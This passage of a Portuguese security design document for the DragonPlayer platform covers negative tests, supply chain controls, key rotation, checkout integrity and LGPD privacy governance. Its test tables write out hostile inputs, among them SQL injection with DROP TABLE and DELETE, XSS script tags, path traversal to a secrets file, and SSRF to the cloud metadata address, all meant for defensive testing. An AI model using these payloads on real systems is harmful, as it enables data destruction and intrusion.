| ID | Cenário de Abuso (Vetor Testado) | Entrada / Condição Hostil | Comportamento Esperado (*Fail-Closed*) |
| :--- | :--- | :--- | :--- |
| **NEG-INJ-01** | **SQL Injection Clássico e Boolean-Based (`node:sqlite`)** | Enviar `' OR '1'='1' --` ou `'; DROP TABLE leads; --` em busca, filtro, formulário e webhook | Prepared statement trata entrada como string literal inofensiva; nenhuma tabela alterada e nenhum dado extra retornado. |
| **NEG-INJ-02** | **SQL Injection via Parâmetro de Ordenação (`ORDER BY`)** | Enviar `?sort=created_at;DELETE FROM leads--&order=ASC` | Allowlist estrita de colunas rejeita o parâmetro (`400 Bad Request`) ou aplica ordenação padrão segura. |
| **NEG-INJ-03** | **XSS Armazenado em Nome/Observação de Lead** | Cadastrar lead com nome `<script>alert(1)</script><img src=x onerror=alert(1)>` e abrir no `AdminPanel` | Renderização React escapa integralmente o HTML; CSP (`helmet` v9) bloqueia qualquer script inline. |
| **NEG-INJ-04** | **CSV Formula Injection (6 Prefixos Gatilho)** | Exportar leads cujos campos iniciam com `=`, `+`, `-`, `@`, `\t=` e `\r+` | Todas as células perigosas saem prefixadas com `'` e devidamente encapsuladas em aspas RFC 4180; nenhuma fórmula executa no Excel/Calc. |
| **NEG-INJ-05** | **Upload de Arquivo Disfarçado ou Oversized (`multer`)** | Enviar binário `.exe`/`.sh` renomeado para `leads.csv` ou CSV acima do limite configurado | `multer` e validador de conteúdo rejeitam com `400`/`413` e removem imediatamente qualquer resíduo temporário. |
| **NEG-INJ-06** | **Path Traversal em Nome de Arquivo ou ID de Instância** | Enviar `originalname: "../../.secrets.json"` no upload ou `instanceId: "../../data"` na API Playwright | Nome original descartado; `instanceId` rejeitado por `zod` v4 (UUID estrito) + verificação `path.resolve`. |

### 10.5 Testes Negativos — SSRF, LGPD (Opt-out), Rate Limit, Circuit Breaker & Playwright

| ID | Cenário de Abuso (Vetor Testado) | Entrada / Condição Hostil | Comportamento Esperado (*Fail-Closed*) |
| :--- | :--- | :--- | :--- |
| **NEG-ADV-01** | **SSRF para Metadata Cloud / Loopback** | Configurar Webhook HTTP de campanha para `http://169.254.169.254/latest/meta-data/`, `http://127.0.0.1:3000` ou `http://[::1]/` | Validador anti-SSRF bloqueia na criação e no disparo, registra `SSRF_TARGET_BLOCKED` e envia alerta Telegram. |
| **NEG-ADV-02** | **SSRF via Redirect 302 para Rede Interna** | Apontar Webhook HTTP para domínio público que responde `302 Location: http://10.0.0.1/admin` | Cliente HTTP desabilita redirecionamentos automáticos (ou revalida IP do destino), abortando a conexão. |
| **NEG-ADV-03** | **Condição de Corrida de Opt-out Durante Campanha Ativa** | Agendar campanha para 1.000 leads; acionar Opt-out do lead #500 enquanto a fila processa o lead #100 | Quando o worker alcança o lead #500, a verificação atômica pré-envio aborta a transmissão com `SUPPRESSED_OPT_OUT`. |
| **NEG-ADV-04** | **Tentativa de Reativação Indevida via Reimportação CSV** | Reimportar CSV de 12.000 leads contendo telefone que já está na Lista de Supressão (Opt-out) | Pipeline preserva integralmente o status `OPT_OUT`; titular continua bloqueado para disparos. |
| **NEG-ADV-05** | **Falha Consecutiva / Credencial Inválida em Canal (Circuit Breaker)** | Simular respostas `401 Unauthorized` ou `N` erros `429`/`503` consecutivos da API do Telegram/WhatsApp | Circuit Breaker abre (`OPEN`), pausa automaticamente a campanha, preserva checkpoint e dispara alerta Telegram. |
| **NEG-ADV-06** | **Isolamento Cross-Instance em `playwright-core`** | Armazenar cookie de teste na Instância A (`instances/<A>/user-data`) e inspecionar contexto da Instância B (`instances/<B>/user-data`) | Instância B possui zero visibilidade de cookies, `localStorage` ou `IndexedDB` da Instância A. |
| **NEG-ADV-07** | **Headers de Segurança (`helmet` v9) & CORS Hostil** | Enviar `Origin: https://evil.invalid` em rota autenticada e inspecionar headers de resposta | CORS recusa origem não listada; resposta inclui `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, CSP e não expõe `X-Powered-By`. |

### 10.6 Quality Gates de Segurança no Ciclo de Engenharia

Nenhuma alteração em módulos críticos (`server/security/*`, `src/security/*`, rotas de webhook, pipeline `multer`/CSV ou gerenciador `playwright-core`) é promovida a produção sem satisfazer os quatro *Quality Gates* abaixo:

1. **Gate 1 — Validação Estática & Tipagem Estrita:** `TypeScript` estrito sem `any` implícito em fronteiras de entrada e zero regras de lint de segurança suprimidas.
2. **Gate 2 — Auditoria de Dependências:** `npm audit` sem vulnerabilidades `HIGH` ou `CRITICAL` exploráveis em dependências de produção.
3. **Gate 3 — Suíte de Testes Negativos:** 100% dos casos `NEG-CRY-*`, `NEG-AUTH-*`, `NEG-WH-*`, `NEG-INJ-*` e `NEG-ADV-*` aprovados.
4. **Gate 4 — Verificação Anti-Segredos:** Varredura automatizada confirmando zero tokens, chaves privadas, `.secrets.json` ou PII real no diff de commit.

---

## 11. Cadeia de Suprimentos (*Supply Chain*), Ciclo de Vida de Chaves & Continuidade de Negócios

A segurança de uma plataforma em produção não se encerra no código da aplicação: vulnerabilidades em bibliotecas transitivas, má gestão da rotação de chaves mestras ou backups sem separação de custódia podem comprometer toda a arquitetura defensiva construída nas camadas superiores. Esta seção estabelece os controles operacionais de **Supply Chain Security**, **Key Management Lifecycle** e **Backup & Disaster Recovery (DRP)** do DragonPlayer.

### 11.1 Segurança da Cadeia de Suprimentos de Software (*Supply Chain*)

Ataques modernos a aplicações Node.js frequentemente miram o ecossistema npm (*typosquatting*, comprometimento de mantenedores e dependências transitivas profundas). A arquitetura do DragonPlayer adota o princípio de **Superfície Mínima de Dependências**:

#### 1. Preferência Deliberada por Módulos Nativos do Runtime Node.js
- **`node:crypto` nativo:** Toda a camada criptográfica (`AES-256-GCM`, `HMAC-SHA-256`, `crypto.randomBytes`, `crypto.timingSafeEqual`) utiliza exclusivamente a implementação nativa auditada sobre OpenSSL — eliminando bibliotecas criptográficas JS terceiras (`crypto-js`, wrappers JWT inchados, etc.) e suas árvores de dependências.
- **`node:sqlite` nativo:** O acesso transacional ao banco de dados utiliza o driver nativo do Node.js, eliminando addons C++ nativos de terceiros que frequentemente quebram em atualizações de runtime ou introduzem superfícies de compilação (`node-gyp`) desnecessárias na imagem Docker.

#### 2. Seleção Criteriosa de Bibliotecas de Segurança
- **`helmet` v9:** Pacote consolidado e amplamente auditado para endurecimento de cabeçalhos HTTP.
- **`zod` v4:** Validação declarativa com zero dependências transitivas externas e alta performance para validação de lotes massivos de 12.000+ leads.
- **`multer`:** Middleware maduro para multipart/form-data configurado com limites rígidos de memória/tamanho e validação de MIME.
- **`playwright-core`:** Utilizado especificamente em sua variante `-core` (sem acoplamento desnecessário de runners de teste em produção), com controle explícito da versão do binário Chromium empacotado no container Docker.

#### 3. Controles de Integridade de Build e Atualização de CVEs

| Controle de Supply Chain | Prática Aplicada no DragonPlayer | Frequência / Gatilho |
| :--- | :--- | :--- |
| **Lockfile Determinístico (`package-lock.json`)** | Instalação em CI e Docker exclusivamente via `npm ci` (nunca `npm install` livre em build de produção) | Todo build de imagem |
| **Desativação de Scripts Arbitrários** | Inspeção rigorosa de lifecycle scripts (`postinstall`) em novas dependências antes da aprovação em PR | Toda adição de pacote |
| **SLA de Remediação de CVEs** | `CRITICAL`: <= 24h; `HIGH`: <= 7 dias; `MEDIUM`: <= 30 dias; `LOW`: próximo ciclo planejado | Auditoria semanal (`npm audit`) |
| **Fixação de Base Image Docker** | Imagens base oficiais minimalistas fixadas por versão/digest, atualizadas periodicamente para patches de OpenSSL/glibc/Chromium | Mensal ou sob CVE crítico |
| **Inventário de Componentes (SBOM)** | Rastreabilidade completa de dependências diretas e transitivas de produção separadas de `devDependencies` | Por release |

### 11.2 Gestão do Ciclo de Vida de Chaves Criptográficas

O DragonPlayer opera com duas famílias de segredos raiz residentes em `server/data/.secrets.json`:
1. **Chave Mestra de Cifragem (`MASTER_ENCRYPTION_KEY` — 256 bits / 32 bytes):** Utilizada pelo módulo `server/security/crypto.ts` (AES-256-GCM) para proteger credenciais de integração (NixPay, Telegram, WhatsApp Cloud API, Evolution API, Webhooks HTTP) e snapshots de sessão do `playwright-core`.
2. **Segredo de Assinatura Administrativa (`ADMIN_HMAC_SECRET` — 256 bits / 32 bytes):** Utilizado pelo módulo `server/security/authMiddleware.ts` para assinar e verificar tokens administrativos HMAC-SHA-256.

#### Fases do Ciclo de Vida (NIST SP 800-57)

```mermaid
flowchart LR
    G["1. Geração\nCSPRNG 256-bit\n(node:crypto)"] --> S["2. Armazenamento\nserver/data/.secrets.json\nPermissão 0600 + Volume Isolado"]
    S --> U["3. Uso Operacional\nSeparação por Contexto\n(AES-GCM vs HMAC-SHA256)"]
    U --> R["4. Rotação Zero-Downtime\nEnvelope Versionado (v1 -> v2)\nRe-cifragem Transacional"]
    R --> E["5. Revogação / Destruição\nRemoção de Chave Antiga\nInvalidação de Sessões"]
    E -.->|"Ciclo Periódico ou Incidente"| G
```

#### Procedimento de Rotação de Chave Mestra (*Zero-Downtime Key Rotation*)

Graças ao versionamento explícito do envelope criptográfico (`v1:<iv>:<authTag>:<ciphertext>`), a rotação periódica (recomendada a cada 180 dias ou imediatamente em caso de incidente SEV-1) ocorre sem perda de dados:

1. **Provisionamento da Nova Versão (`v2`):** Gera-se uma nova chave de 256 bits via CSPRNG e registra-se como chave ativa de escrita (`v2`), mantendo `v1` temporariamente apenas para leitura (*dual-read, single-write*).
2. **Job Transacional de Re-cifragem:** Em transação controlada no `node:sqlite`, cada credencial de integração e cada snapshot `session.snapshot.enc` de instância `playwright-core` é decifrado com `v1` em memória volátil e imediatamente re-cifrado com `v2` + novo IV CSPRNG de 12 bytes.
3. **Verificação de Integridade Pós-Migração:** Confirma-se que zero registros no banco ou em disco permanecem com prefixo `v1:`.
4. **Aposentadoria da Chave `v1`:** Remove-se a chave `v1` do arquivo ativo `server/data/.secrets.json` e reinicia-se o processo graciosamente.

#### Procedimento de Rotação do Segredo HMAC Administrativo

A rotação de `ADMIN_HMAC_SECRET` invalida instantaneamente todas as sessões ativas do `AdminPanel`. Em rotação planejada (manutenção), comunica-se a janela de reautenticação; em resposta a incidente (Runbook E), executa-se imediatamente como mecanismo de *kill switch* global de sessões.

### 11.3 Estratégia de Backup Seguro, Separação de Custódia & DRP

Um erro recorrente em arquiteturas auto-hospedadas é arquivar o banco de dados SQLite e o arquivo `.secrets.json` dentro do mesmo pacote `.tar.gz` no mesmo bucket de backup. Se esse backup for comprometido, toda a criptografia em repouso torna-se ineficaz. O DragonPlayer adota o princípio de **Separação de Custódia (*Split Custody*)**:

| Ativo Backupeado | Método Seguro de Extração | Frequência | Armazenamento & Custódia |
| :--- | :--- | :--- | :--- |
| **Banco `node:sqlite`** | Snapshot consistente (`VACUUM INTO` ou SQLite Online Backup API) evitando corrupção de escrita concorrente | Diário (incremental/completo) | Cifrado em trânsito e em repouso no repositório primário de backups (contém apenas credenciais cifradas em AES-256-GCM). |
| **Chaves Mestras (`server/data/.secrets.json`)** | Exportação controlada apenas na criação e em eventos de rotação de chave | Sob evento (criação/rotação) | **Cofre separado (Custódia Segregada)** — jamais armazenado no mesmo bucket/diretório do dump SQLite. |
| **Snapshots `playwright-core`** | Apenas `session.snapshot.enc` (já cifrados em AES-256-GCM); diretórios de cache bruto do Chromium são excluídos do backup | Conforme pareamento / diário | Mesma custódia do backup de dados; inúteis sem a chave mestra segregada. |

#### Testes Periódicos de Restauração (DRP — Disaster Recovery Plan)
- **RPO (Recovery Point Objective):** <= 24 horas para base de leads e histórico; reconciliação de pagamentos NixPay pode ser revalidada contra a API/extrato oficial do gateway.
- **RTO (Recovery Time Objective):** <= 2 horas em ambiente Docker limpo a partir da imagem versionada + volume restaurado + injeção segura de `.secrets.json`.
- **Simulação Trimestral de Restore:** Restauração em ambiente isolado de homologação validando integridade do SQLite (`PRAGMA integrity_check`), decifragem bem-sucedida de credenciais de teste via `crypto.ts` e preservação integral da Lista de Supressão (Opt-out LGPD).

### 11.4 Segregação de Ambientes (Desenvolvimento, Homologação e Produção)

| Dimensão | Desenvolvimento (Local) | Homologação (Staging) | Produção (Dragon Play / DragonPlayer) |
| :--- | :--- | :--- | :--- |
| **Chaves Mestras e Segredos** | Chaves efêmeras locais descartáveis | Chaves exclusivas de staging | Chaves únicas de produção (`0600`, custódia segregada) |
| **Credenciais NixPay / Canais** | Sandbox / mocks locais | Contas de teste / sandbox dedicadas | Credenciais reais de produção (nunca usadas em Dev/Staging) |
| **Base de Leads (LGPD)** | **100% dados sintéticos/fictícios** | **100% dados sintéticos/anonimizados** | Base real de leads com controle rigoroso de acesso |
| **Headers HTTPS / HSTS / CSP** | HTTP local permitido em `localhost` | HTTPS obrigatório (espelho de produção) | HTTPS TLS 1.3 obrigatório + HSTS + `helmet` v9 completo |
| **Alertas Telegram** | Desabilitado ou bot de dev | Canal de testes de engenharia | Canal administrativo restrito de operações/segurança |

---

## 12. Segurança do Fluxo Comercial End-to-End (Funil -> Checkout NixPay -> `UserDashboard`)

Como motor de receita do ecossistema Dragon Play, o DragonPlayer processa a jornada completa desde o primeiro clique de um visitante anônimo na Landing Page até a confirmação financeira no gateway **NixPay** e a liberação de acesso na **`UserDashboard`**. Vulnerabilidades de lógica de negócio (*Business Logic Flaws*) nessa jornada podem causar prejuízo financeiro direto mesmo quando a infraestrutura e a criptografia estão intactas. Por isso, cada transição comercial é protegida por invariantes verificadas exclusivamente no servidor.

### 12.1 Integridade de Preços, Planos e Ofertas (*Server-Side Authoritative Pricing*)

Um vetor clássico em checkouts web é a manipulação de parâmetros no cliente (*Parameter Tampering*), como alterar o campo `amount`, `price`, `discount` ou `currency` no payload JSON enviado pelo navegador antes da criação da cobrança.

- **Regra Invariante:** O frontend envia **exclusivamente** o identificador do plano/oferta (`planId`) e eventuais códigos promocionais (`couponCode`). O backend consulta o catálogo autoritativo no `node:sqlite`, valida vigência/limites do cupom e calcula o valor exato em centavos (inteiros, sem aritmética de ponto flutuante) antes de criar a intenção de pagamento na API da **NixPay**.
- **Validação de Valor na Reconciliação:** Ao receber o webhook de pagamento aprovado da NixPay, o servidor compara não apenas a assinatura HMAC e o `transactionId`, mas também se o **valor efetivamente pago (`paidAmount`)** e a **moeda** correspondem exatamente ao valor esperado para o pedido registrado no SQLite. Divergências bloqueiam a liberação automática e disparam alerta `CRITICAL` no Telegram.
- **Imunidade a Over-Discount e Números Negativos:** Esquemas `zod` v4 impõem inteiros estritamente positivos para quantidades e valores, descartando qualquer campo monetário injetado pelo cliente.

### 12.2 Proteção contra Enumeração de Pedidos e Manipulação de Checkout

- **Identificadores Não Previsíveis:** Pedidos, sessões de checkout e referências externas enviadas ao gateway NixPay utilizam **UUID v4 (122 bits de entropia)** em vez de IDs autoincrementais (`1001`, `1002`, `1003`), impedindo que terceiros enumerem volume de vendas, faturamento ou páginas de status de outros compradores.
- **Expiração de Intenções de Checkout:** Cobranças pendentes possuem janela de validade definida; pedidos expirados transitam para `expired` e não podem ser reutilizados em ataques de confusão de estado.
- **Proteção contra Dupla Cobrança / Duplo Provisionamento:** Além da idempotência no webhook de entrada, a criação de checkout utiliza chaves de idempotência associadas à intenção do comprador, prevenindo criação de múltiplas cobranças idênticas em cliques repetidos ou oscilações de rede móvel.
- **Zero Armazenamento de Dados de Cartão (Escopo PCI Minimizado):** O DragonPlayer **não armazena** números de cartão de crédito (PAN), CVV ou dados sensíveis de pagamento em seu banco SQLite ou logs. Todo o processamento financeiro sensível é delegado integralmente ao gateway **NixPay** sobre TLS 1.2+/1.3, armazenando localmente apenas referências transacionais opacas (`transactionId`, status, valor e timestamps).

### 12.3 Máquina de Estados Transacional de Pagamento NixPay

Para eliminar falhas de corrida (*race conditions*) e entregas fora de ordem em webhooks financeiros, o ciclo de vida de um pedido segue uma **Máquina de Estados Finita (FSM)** imposta dentro de transações atômicas no `node:sqlite`:

```mermaid
stateDiagram-v2
    [*] --> CREATED: Checkout iniciado (preço calculado no servidor)
    CREATED --> PENDING: Cobrança registrada no gateway NixPay
    PENDING --> PAID: Webhook NixPay assinado + valor validado (libera UserDashboard)
    PENDING --> EXPIRED: Janela de pagamento expirada sem confirmação
    PENDING --> CANCELED: Cancelamento explícito antes da liquidação
    PAID --> REFUNDED: Webhook NixPay de reembolso (revoga acesso na UserDashboard)
    PAID --> CHARGEBACK: Webhook NixPay de disputa/estorno (revoga acesso + alerta Telegram)
    EXPIRED --> [*]
    CANCELED --> [*]
    REFUNDED --> [*]
    CHARGEBACK --> [*]
```

#### Matriz de Transições Permitidas vs. Rejeitadas

| Estado Atual no SQLite | Evento Recebido (NixPay) | Ação da Máquina de Estados | Efeito na `UserDashboard` |
| :--- | :--- | :--- | :--- |
| `CREATED` / `PENDING` | `payment.paid` (valor válido) | **Aceita** -> transita para `PAID` | Provisiona acesso e dispara boas-vindas (respeitando Opt-in/Opt-out) |
| `PAID` | `payment.paid` (retry duplicado) | **Idempotente** (`200 OK`, no-op) | Nenhuma duplicação de acesso ou mensagem |
| `PAID` | `payment.pending` (evento atrasado) | **Ignora regressão** (mantém `PAID`) | Acesso preservado sem interrupção indevida |
| `PAID` | `payment.refunded` / `chargeback` | **Aceita** -> transita para estado terminal | **Revoga acesso imediatamente** + registra `HistoryTab` + alerta Telegram |
| `EXPIRED` / `CANCELED` | `payment.paid` (pagamento tardio) | **Quarentena / Alerta Manual** | Não libera automaticamente sem revisão; dispara alerta operacional Telegram |
| `REFUNDED` / `CHARGEBACK` | Qualquer evento anterior | **Rejeita** (estado terminal imutável) | Acesso permanece revogado |

### 12.4 Provisionamento Seguro na `UserDashboard` & Revogação em Chargeback

- **Princípio do Menor Privilégio na `UserDashboard`:** O cliente autenticado visualiza exclusivamente os recursos vinculados ao seu `ownerId` e aos seus pedidos em estado `PAID`.
- **Revogação Automática em Estorno/Chargeback:** Assim que o webhook assinado do NixPay confirma `refunded` ou `chargeback`, a mesma transação SQLite que atualiza o pedido revoga o direito de acesso associado na `UserDashboard`, impedindo uso contínuo após estorno financeiro.
- **Proteção contra Compartilhamento Abusivo:** Metadados de sessão e limites de taxa na `UserDashboard` reduzem risco de scraping de conteúdo ou abuso de credenciais de cliente.

### 12.5 Segurança de Tracking, Parâmetros UTM e Redirecionamentos no Funil

Landing pages de performance recebem rotineiramente parâmetros de rastreamento (`utm_source`, `utm_medium`, `utm_campaign`, `utm_content`, `ref`, `redirect`). Sem sanitização, esses parâmetros tornam-se vetores de **DOM-based XSS**, **Open Redirect** e **Header Injection**:

1. **Validação de Parâmetros UTM (`zod` v4):** Comprimento limitado (ex.: <= 128 caracteres) e conjunto estrito de caracteres seguros (`[a-zA-Z0-9._-]`), descartando tags HTML, aspas ou caracteres de controle antes de persistir a atribuição do lead.
2. **Prevenção contra Open Redirect:** Qualquer redirecionamento pós-captura ou pós-checkout valida o destino contra uma **allowlist de rotas internas ou domínios oficiais autorizados** — jamais redirecionando cegamente para URLs arbitrárias recebidas na query string (`?next=https://phishing.invalid`).
3. **Ausência de PII em Query Strings:** E-mails, telefones ou tokens de acesso jamais são propagados em parâmetros `GET` de URL, evitando vazamento em histórico do navegador, cabeçalhos `Referer` e logs de proxies intermediários.

---

## 13. Segurança de Canais Omnichannel — Controles Específicos por Provedor

Cada canal de comunicação integrado ao DragonPlayer possui um modelo de autenticação, superfície de ameaças e regras de reputação próprias. Uma abordagem genérica "tamanho único" deixaria brechas específicas de cada protocolo. Abaixo estão os controles defensivos desenhados especificamente para cada integração.

### 13.1 Telegram Bot API

- **Cofre de Token:** O `Telegram Bot Token` é cifrado em repouso com **AES-256-GCM** (`server/security/crypto.ts`) e jamais exposto em texto claro na UI, em logs ou em mensagens de erro.
- **Validação de `chat_id` e Escopo de Alertas:** O canal de alertas críticos de segurança utiliza um `chat_id` administrativo explicitamente configurado e validado, impedindo que comandos ou respostas de terceiros redirecionem alertas internos.
- **Prevenção contra Markdown / HTML Injection em Mensagens:** Ao interpolar nomes de leads ou metadados em mensagens formatadas (HTML/MarkdownV2 do Telegram), caracteres especiais (`<`, `>`, `&`, `_`, `*`, `[`, `]`, `` ` ``) são escapados rigorosamente, impedindo que um lead malicioso injete links falsos (*link spoofing*) ou quebre a renderização do disparo.
- **Respeito Nativo ao `retry_after`:** Respostas `429 Too Many Requests` da API do Telegram têm seu campo `parameters.retry_after` respeitado automaticamente pelo motor de backoff e pelo Circuit Breaker.

### 13.2 WhatsApp Business Cloud API (Meta Graph API)

- **Proteção de System User Access Tokens:** Os tokens permanentes ou de longa duração da Meta possuem privilégio elevado sobre a conta WABA (*WhatsApp Business Account*). São armazenados exclusivamente em envelope AES-256-GCM e trafegam apenas no header `Authorization: Bearer` sobre HTTPS TLS 1.2+/1.3 para o domínio oficial `graph.facebook.com`.
- **Verificação de Webhooks da Meta (`X-Hub-Signature-256`):** Quando webhooks de status de entrega ou opt-out da Meta são processados, o backend valida a assinatura SHA-256 sobre o `rawBody` com `crypto.timingSafeEqual` utilizando o App Secret cifrado, além de validar o `hub.verify_token` no handshake inicial.
- **Preservação do *Quality Rating* e Conformidade Meta:** A combinação de verificação atômica de Opt-out, exigência de Opt-in, limites por minuto/diários e pausa automática via Circuit Breaker em erros de template/rejeição protege o número oficial da marca contra rebaixamento de qualidade (*Flagged / Restricted*) ou banimento.

### 13.3 Evolution API (Instâncias WhatsApp Gerenciadas)

- **Isolamento de API Keys:** Chaves de acesso à Evolution API são cifradas em repouso via `crypto.ts` e transmitidas apenas no header `apikey` em conexões HTTPS dedicadas.
- **Proteção do Fluxo de Pareamento (QR Code):** QR codes gerados para pareamento de instâncias são entregues exclusivamente sob sessão administrativa autenticada (`AdminPanel` + HMAC-SHA-256), nunca cacheados em disco público e com `Cache-Control: no-store`, impedindo que terceiros escaneiem e sequestrem a instância durante o pareamento.
- **Cadência Humanizada e Isolamento de Falhas:** Cada instância possui seu próprio orçamento de envios por minuto/dia e seu próprio estado de Circuit Breaker — uma falha ou desconexão na Instância A não compromete nem dispara erros em cascata na Instância B.

### 13.4 Webhooks HTTP Customizados (Saída de Campanhas e Eventos)

- **Credenciais de Saída Cifradas:** `Bearer` tokens, API keys ou segredos de assinatura configurados para headers de Webhooks HTTP são cifrados em AES-256-GCM no `node:sqlite`.
- **Defesa em Profundidade contra SSRF:** Validação dupla — no momento do cadastro da URL no `AdminPanel` **e** novamente no momento da execução do disparo (mitigando *DNS Rebinding* entre o cadastro e a execução) — bloqueando IPs privados RFC 1918, loopback, link-local (`169.254.169.254`) e redirecionamentos automáticos.
- **Limites de Conexão e Resposta:** Timeouts estritos de conexão e leitura, limite máximo de bytes lidos no corpo da resposta remota (prevenindo *memory exhaustion* por servidor remoto malicioso retornando stream infinito) e descarte de respostas não confiáveis.

### 13.5 Segurança na Renderização de Templates de Mensagens

Campanhas omnichannel utilizam placeholders dinâmicos (ex.: `{{nome}}`, `{{oferta}}`) preenchidos com dados de cada lead:

- **Substituição Segura Sem Execução de Código:** O motor de templates realiza substituição estritamente declarativa de tokens permitidos — **nunca** utiliza `eval()`, `new Function()`, motores de template com execução arbitrária de expressões (*Server-Side Template Injection — SSTI*) ou acesso a protótipos JavaScript (`__proto__`, `constructor`, `prototype`).
- **Prevenção contra Prototype Pollution na Interpolação:** O lookup de variáveis no objeto de contexto do lead utiliza `Object.hasOwn()` sobre uma allowlist de campos seguros (ex.: primeiro nome, plano, link oficial), impedindo que chaves maliciosas acessem propriedades internas do runtime.
- **Sanitização de Links e Quebras de Controle:** Caracteres de controle invisíveis ou nulos (`\x00`) são removidos e o tamanho final da mensagem é validado contra os limites máximos de cada canal antes da transmissão.

---

## 14. Governança de Privacidade Avançada (LGPD — RoPA & Avaliação de Impacto DPIA)

Em operações de marketing digital, funis de vendas e disparo omnichannel em escala (12.000+ leads por lote), a conformidade com a **Lei Geral de Proteção de Dados Pessoais (Lei nº 13.709/2018 — LGPD)** precisa ir além de uma cláusula genérica de termos de uso: ela exige **rastreabilidade estrutural do ciclo de vida do dado pessoal**. Esta seção documenta o inventário de tratamento (*Record of Processing Activities — RoPA*), a matriz de operadores externos, a estratégia de anonimização compatível com Lista de Supressão e a avaliação de impacto (DPIA / RIPD simplificado) do DragonPlayer.

### 14.1 Inventário de Operações de Tratamento de Dados (RoPA — Art. 37 LGPD)

| Ativo / Categoria de Dado | Finalidade Específica do Tratamento | Base Legal (Art. 7º LGPD) | Armazenamento & Proteção | Prazo de Retenção / Descarte |
| :--- | :--- | :--- | :--- | :--- |
| **Dados Cadastrais de Lead** (Nome, Telefone E.164, E-mail, Origem UTM/`sourceId`) | Captação no funil, qualificação comercial e comunicação omnichannel autorizada | Consentimento (Art. 7º, I — Opt-in registrado) ou Execução de procedimentos preliminares (Art. 7º, V) | `node:sqlite` em volume isolado `0600`, validação `zod` v4, acesso restrito ao `AdminPanel` | Enquanto houver consentimento ativo ou até solicitação de eliminação/anonimização |
| **Registro de Consentimento (Opt-in) e Supressão (Opt-out)** | Comprovação de autorização prévia e bloqueio atômico definitivo de novos disparos | Cumprimento de obrigação legal/regulatória (Art. 7º, II) e Exercício regular de direitos (Art. 7º, VI) | `node:sqlite` com índice único normalizado e trilha na `HistoryTab` | Retido de forma minimizada (hash/identificador de supressão) para garantir não recontato futuro |
| **Dados Transacionais de Checkout** (ID de pedido UUID, valor, status NixPay, vínculo `ownerId`) | Processamento de compra, reconciliação financeira e provisão de acesso na `UserDashboard` | Execução de contrato (Art. 7º, V) e Obrigação legal fiscal/tributária (Art. 7º, II) | `node:sqlite` (zero dados de cartão PAN/CVV armazenados localmente) | Conforme prazo legal fiscal/contratual aplicável ao controlador |
| **Logs de Auditoria & Segurança** (`actor_id`, `origin_ip`, `action`, `timestamp_utc`) | Prevenção a fraudes, segurança da informação, auditoria forense e prestação de contas | Legítimo interesse para segurança / proteção ao crédito e prevenção a fraudes (Art. 7º, IX / II) | `HistoryTab` (`node:sqlite`) com redação automática de segredos e PII excedente | Janela rotativa definida pela política do controlador (ex.: 180–365 dias) |
| **Credenciais de Integração & Sessões Operacionais** | Operação técnica dos canais (Telegram, WhatsApp, Evolution, NixPay, `playwright-core`) | Não constitui PII de titulares finais (ativos técnicos corporativos) | AES-256-GCM (`crypto.ts`) + `server/data/.secrets.json` (`0600`) | Revogadas e re-cifradas conforme ciclo de vida de chaves (Seção 11.2) |

### 14.2 Matriz de Compartilhamento com Operadores Externos

O DragonPlayer atua como plataforma de orquestração que transmite estritamente o conjunto mínimo necessário de dados (*data minimization*) aos provedores externos autorizados pelo controlador:

| Operador / Provedor Externo | Dados Estritamente Transmitidos | Canal de Transporte | Proteção de Credencial & Contrato |
| :--- | :--- | :--- | :--- |
| **NixPay (Gateway de Pagamento)** | Referência UUID do pedido, valor calculado no servidor, identificação mínima do pagador | HTTPS TLS 1.2+/1.3 | Chaves API e segredo de webhook cifrados em AES-256-GCM; webhook validado via HMAC + anti-replay |
| **Meta (WhatsApp Business Cloud API)** | Telefone E.164 de destinatário com Opt-in válido (e fora da Lista de Supressão) + template/mensagem | HTTPS TLS 1.2+/1.3 | System User Token cifrado em AES-256-GCM; rate limit + Circuit Breaker |
| **Telegram Bot API** | `chat_id` autorizado + mensagem sanitizada (ou alerta sanitizado sem PII para canal admin) | HTTPS TLS 1.2+/1.3 | Bot Token cifrado em AES-256-GCM; escape contra Markdown/HTML injection |
| **Evolution API** | Instância isolada + telefone E.164 validado + conteúdo sanitizado | HTTPS TLS 1.2+/1.3 | API Key cifrada em AES-256-GCM; isolamento de cadência por instância |
| **Webhooks HTTP de Destino** | Payload estrito configurado pelo administrador | HTTPS obrigatório | Validador anti-SSRF pré-disparo + Bearer tokens cifrados em AES-256-GCM |

### 14.3 Eliminação vs. Lista de Supressão (*Right to Erasure* sem Reativação Acidental)

Um dilema clássico de engenharia em privacidade (LGPD Art. 18, VI — eliminação dos dados pessoais) ocorre quando um titular pede simultaneamente *"nunca mais me envie mensagens"* e *"apague meus dados"*. Se o sistema simplesmente executar `DELETE FROM leads` sem qualquer vestígio na Lista de Supressão, uma futura importação de 12.000 leads via CSV pode reinserir o mesmo número e disparar mensagens novamente, violando o Opt-out.

O DragonPlayer resolve esse conflito de forma elegante e aderente à LGPD:
1. **Anonimização dos Dados Cadastrais do Lead:** Nome, e-mail em texto claro, telefone em texto claro, atributos comerciais e metadados de funil são sobrescritos/removidos de forma irreversível.
2. **Retenção Mínima de Hash Criptográfico na Lista de Supressão:** Armazena-se na Lista de Supressão apenas um **digest criptográfico com chave (HMAC-SHA-256)** do identificador normalizado (telefone E.164 / e-mail), tornando impossível reverter o hash para descobrir o telefone do titular, mas permitindo verificar deterministicamente em tempo constante se um futuro lead importado ou enfileirado pertence a um titular que revogou o consentimento.
3. **Trilha de Comprovação:** Registra-se na `HistoryTab` o evento `LGPD_ERASURE_COMPLETED` com o `event_id` e o timestamp UTC, sem reter o dado pessoal apagado no texto do log.

### 14.4 Avaliação de Impacto à Proteção de Dados (DPIA / RIPD Simplificado)

| Cenário de Risco de Privacidade | Impacto ao Titular | Probabilidade | Controles Técnicos no DragonPlayer | Risco Residual |
| :--- | :---: | :---: | :--- | :---: |
| **Envio de campanha promocional após Opt-out** | Alto (importunação / violação Art. 8º §5º) | Média (sem guarda) | Consulta atômica à Lista de Supressão imediatamente antes de cada envio individual + preservação em reimportações | **Muito Baixo** |
| **Exfiltração da base de leads (12.000+ registros)** | Crítico (vazamento de PII) | Baixa | `AdminPanel` protegido por HMAC-SHA-256, alerta Telegram em `EXPORT_CSV_GENERATED`, volume SQLite `0600` fora do webroot, Docker não-root | **Baixo** |
| **Execução de código na máquina do operador ao abrir CSV de leads** | Alto (comprometimento da estação admin) | Média | Sanitizador obrigatório de CSV Formula Injection (`=`, `+`, `-`, `@`, `\t`, `\r`) em todas as exportações | **Muito Baixo** |
